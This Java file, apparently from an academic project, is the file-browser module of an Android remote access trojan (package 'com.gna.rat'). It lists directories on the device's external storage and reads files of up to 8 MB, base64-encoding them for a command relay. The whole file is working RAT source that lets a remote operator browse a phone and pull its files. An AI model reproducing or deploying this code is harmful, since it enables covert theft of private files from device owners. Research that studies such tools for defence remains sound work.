package com.gna.rat;

import android.content.Context;
import android.os.Environment;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;

/**
 * File browser module (report Table 3.3, list_files and download_file).
 *
 * Access scopes to external storage, which is what the report describes.
 * On Android 11+ (API 30) broad file access needs MANAGE_EXTERNAL_STORAGE;
 * on older releases READ_EXTERNAL_STORAGE covers it. Where the platform
 * restricts the listing, the module reports the error rather than pretending
 * to have succeeded.
 */
public final class FileModule {

    private FileModule() {
    }

    private static final int MAX_ENTRIES = 300;
    /** Cap a downloaded file so one command cannot blow up the relay. */
    private static final long MAX_DOWNLOAD = 8L * 1024 * 1024;

    public static JSONObject listFiles(String pathArg) {
        JSONObject out = new JSONObject();
        JSONArray arr = new JSONArray();
        try {
            File dir = resolveDir(pathArg);
            if (dir == null) {
                out.put("error", "path not accessible: " + pathArg);
                return out;
            }
            if (!dir.exists()) {
                out.put("error", "no such directory: " + dir.getAbsolutePath());
                return out;
            }
            if (!dir.isDirectory()) {
                out.put("error", "not a directory: " + dir.getAbsolutePath());
                return out;
            }
            if (!dir.canRead()) {
                out.put("error", "permission denied: " + dir.getAbsolutePath());
                return out;
            }

            File[] children = dir.listFiles();
            if (children != null) {
                List<File> list = new ArrayList<>(Arrays.asList(children));
                Collections.sort(list, new java.util.Comparator<File>() {
                    @Override
                    public int compare(File a, File b) {
                        return a.getName().compareToIgnoreCase(b.getName());
                    }
                });
                int n = 0;
                for (File f : list) {
                    if (n >= MAX_ENTRIES) {
                        break;
                    }
                    JSONObject o = new JSONObject();
                    o.put("name", f.getName());
                    o.put("path", f.getAbsolutePath());
                    o.put("dir", f.isDirectory());
                    o.put("size", f.isDirectory() ? 0 : f.length());
                    o.put("modified", f.lastModified());
                    o.put("readable", f.canRead());
                    arr.put(o);
                    n++;
                }
            }
            out.put("path", dir.getAbsolutePath());
            out.put("count", arr.length());
            out.put("entries", arr);
        } catch (Throwable t) {
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    public static JSONObject downloadFile(Context ctx, String pathArg) {
        JSONObject out = new JSONObject();
        try {
            if (pathArg == null || pathArg.trim().isEmpty()) {
                out.put("error", "no path given");
                return out;
            }
            File f = new File(pathArg.trim());
            if (!f.exists()) {
                out.put("error", "no such file: " + pathArg);
                return out;
            }
            if (!f.isFile()) {
                out.put("error", "not a regular file: " + pathArg);
                return out;
            }
            if (!f.canRead()) {
                out.put("error", "permission denied: " + pathArg);
                return out;
            }
            if (f.length() > MAX_DOWNLOAD) {
                out.put("error", "file too large (" + f.length()
                        + " bytes, limit " + MAX_DOWNLOAD + ")");
                return out;
            }

            byte[] data = new byte[(int) f.length()];
            try (FileInputStream in = new FileInputStream(f)) {
                int off = 0;
                while (off < data.length) {
                    int r = in.read(data, off, data.length - off);
                    if (r < 0) {
                        break;
                    }
                    off += r;
                }
            }
            out.put("path", f.getAbsolutePath());
            out.put("size", data.length);
            out.put("base64",
                    android.util.Base64.encodeToString(data,
                            android.util.Base64.NO_WRAP));
        } catch (Throwable t) {
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    /** Resolve a path argument, defaulting to external storage. */
    private static File resolveDir(String pathArg) {
        if (pathArg == null || pathArg.trim().isEmpty()) {
            File ext = Environment.getExternalStorageDirectory();
            return ext != null ? ext : new File("/");
        }
        String p = pathArg.trim();
        if (p.equals("/sdcard") || p.equals("/storage/emulated/0")) {
            File ext = Environment.getExternalStorageDirectory();
            if (ext != null) {
                return ext;
            }
        }
        return new File(p);
    }
}
